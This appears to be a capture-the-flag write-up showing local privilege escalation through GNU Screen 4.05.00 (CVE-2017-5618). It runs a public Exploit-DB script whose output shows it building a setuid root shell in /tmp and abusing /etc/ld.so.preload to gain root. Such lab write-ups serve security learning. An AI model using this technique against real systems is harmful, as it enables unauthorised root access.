* **Difficulty**: Medium
* **Categories**: CVE
* **Description**: The host is running a vulnerable version of GNU Screen (4.5.0), which is affected by CVE-2017-5618 allowing privilege escalation to root.
* **Author**: malwaredetective

After logging in, enumerating running processes reveals that `screen` is running in the background. 

```
$ ps -aux
USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root           1  0.0  0.0   4640  1536 pts/0    Ss+  15:12   0:00 /bin/sh -c service ssh start &&     screen -dmS sysm
root          22  0.0  0.0  72308  3908 ?        Ss   15:12   0:00 /usr/sbin/sshd
root          25  0.0  0.0  20112  2444 ?        Ss   15:12   0:00 SCREEN -dmS sysmon /usr/local/bin/background.sh
root          26  0.0  0.0   4580  1408 pts/0    S+   15:12   0:00 tail -f /dev/null
root          27  1.8  0.0   9932  2560 pts/1    Ss+  15:12   0:01 /bin/bash /usr/local/bin/background.sh
root          32  0.0  0.0 107992  7040 ?        Ss   15:13   0:00 sshd: hacker [priv]
hacker        43  0.0  0.0 107992  4276 ?        R    15:13   0:00 sshd: hacker@pts/2
hacker        44  0.0  0.0   4640  1536 pts/2    Ss   15:13   0:00 -sh
root          52  0.0  0.0   4544  1280 pts/1    S+   15:13   0:00 sleep 20
hacker        53  0.0  0.0  38460  3328 pts/2    R+   15:13   0:00 ps -aux
```

Checking the version of screen, we discover that we are running `Screen version 4.05.00`. This version of screen is vulnerable to a https://nvd.nist.gov/vuln/detail/CVE-2017-5618, allowing for local privilege escalation.

```bash
$ screen --version
Screen version 4.05.00 (GNU) 10-Dec-16
```

Searching for exploits, we identify the following script from https://www.exploit-db.com/exploits/41154. We upload a copy of the script to the target and save it as `exploit.sh`.

```bash
$ chmod +x exploit.sh
$ /bin/bash ./exploit.sh
~ gnu/screenroot ~
[+] First, we create our shell and library...
/tmp/libhax.c: In function ‘dropshell’:
/tmp/libhax.c:7:5: warning: implicit declaration of function ‘chmod’; did you mean ‘chroot’? [-Wimplicit-function-declaration]
     chmod("/tmp/rootshell", 04755);
     ^~~~~
     chroot
/tmp/rootshell.c: In function ‘main’:
/tmp/rootshell.c:3:5: warning: implicit declaration of function ‘setuid’; did you mean ‘setbuf’? [-Wimplicit-function-declaration]
     setuid(0);
     ^~~~~~
     setbuf
/tmp/rootshell.c:4:5: warning: implicit declaration of function ‘setgid’; did you mean ‘setbuf’? [-Wimplicit-function-declaration]
     setgid(0);
     ^~~~~~
     setbuf
/tmp/rootshell.c:5:5: warning: implicit declaration of function ‘seteuid’; did you mean ‘setbuf’? [-Wimplicit-function-declaration]
     seteuid(0);
     ^~~~~~~
     setbuf
/tmp/rootshell.c:6:5: warning: implicit declaration of function ‘setegid’ [-Wimplicit-function-declaration]
     setegid(0);
     ^~~~~~~
/tmp/rootshell.c:7:5: warning: implicit declaration of function ‘execvp’ [-Wimplicit-function-declaration]
     execvp("/bin/sh", NULL, NULL);
     ^~~~~~
[+] Now we create our /etc/ld.so.preload file...
[+] Triggering...
' from /etc/ld.so.preload cannot be preloaded (cannot open shared object file): ignored.
[+] done!
No Sockets found in /tmp/screens/S-hacker.
```

The exploit was a success, netting us a root shell. 

```bash
# id
uid=0(root) gid=0(root) groups=0(root),1000(hacker)
```

The exploit created a copy of `/bin/bash` at `/tmp/rootshell` and configured it as an SUID binary. 

```bash
$ ls -la /tmp/rootshell
-rwsr-xr-x 1 root root 8488 Jun 22 18:37 /tmp/rootshell
```

